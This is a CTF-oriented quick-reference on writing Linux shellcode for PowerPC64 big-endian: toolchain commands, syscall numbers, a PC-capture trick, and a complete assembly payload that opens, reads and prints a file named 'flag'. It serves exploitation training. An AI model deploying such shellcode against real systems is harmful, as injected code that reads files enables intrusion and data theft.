# PowerPC64 Big-Endian (ELF V1) Shellcoding

Quick-reference for writing Linux shellcode targeting PPC64 BE (ELF V1 ABI), as seen in qemu-user CTF challenges.

## Toolchain

```bash
sudo apt-get install -y binutils-powerpc64-linux-gnu
# Assemble + extract raw bytes:
powerpc64-linux-gnu-as -mbig -mpower9 -o sc.o sc.S
powerpc64-linux-gnu-objcopy -O binary -j .text sc.o sc.bin
```

`pwntools.shellcraft.powerpc64` does **not** exist in pwntools 4.15 (`shellcraft.powerpc` is 32-bit only). Hand-roll with the assembler above.

## Syscall convention

- `sc` instruction triggers a syscall.
- Syscall number in `r0`.
- Args in `r3, r4, r5, r6, r7, r8`.
- Return value in `r3` (negative errno on failure, summary-overflow flag in CR0.SO).

## Linux PPC64 syscall numbers (subset)

| Name | # |
|------|---|
| exit | 1 |
| read | 3 |
| write | 4 |
| open | 5 |
| close | 6 |
| execve | 11 |
| mmap | 90 |
| mprotect | 125 |
| exit_group | 234 |
| openat | 286 |

(Full table: `arch/powerpc/kernel/syscalls/syscall.tbl` in Linux source.)

## PC-relative addressing (the `bl; mflr` trick)

PPC64 has no PC-relative load. To reference data embedded in the shellcode, capture the PC with a `bl` to the next instruction and `mflr`:

```asm
    bl 1f
1:  mflr 31          # r31 = address of label `1:`
    addi 3, 31, mystr - 1b   # r3 = &mystr
    ...
mystr: .asciz "hello"
```

After this, every embedded data offset is `addi rX, 31, label - 1b`.

`bl` overwrites LR; after `mflr 31` you can use further `bl`/`blr` freely as long as you don't need the original return address (and you stash the PC anchor in a callee-saved reg like r31).

## Writable buffer

The mmap'd shellcode region is `mprotect`'d to R+X before your code runs in challenges like speed4. You **cannot write to your own .text/.data**. Use the guest stack: `addi 28, 1, -1024` gives you ~1KB of writable space below `sp`.

## Example: read a file and print it

```asm
.text
.global _start
_start:
    bl 1f
1:  mflr 31
    addi 28, 1, -1024              # r28 = writable buf

    # open(path, O_RDONLY, 0)
    addi 3, 31, path - 1b
    li   4, 0
    li   5, 0
    li   0, 5
    sc
    mr   30, 3                     # save fd

    # read(fd, buf, 1024)
    mr   3, 30
    mr   4, 28
    li   5, 1024
    li   0, 3
    sc
    mr   29, 3                     # nread

    # write(1, buf, nread)
    li   3, 1
    mr   4, 28
    mr   5, 29
    li   0, 4
    sc

    # exit_group(0)
    li   3, 0
    li   0, 234
    sc

path: .asciz "flag"
```

## Gotchas

- **Signed-vs-unsigned `cmpwi`**: `cmpwi rX, 0; bge` works for FD-returned-by-syscall checks because kernel returns `int` sign-extended into r3.
- **Endianness**: targeting `powerpc64le` (LE, ABI v2) needs `-mlittle` and different ABI rules (no `.opd`). Don't confuse the two — check `file` output: "MSB ... Power ELF V1" = BE V1.
- **Power9 vs older ISA**: `-mpower9` is broad enough for typical syscall shellcode. Drop to `-mpower7` if you hit unsupported mnemonic warnings.
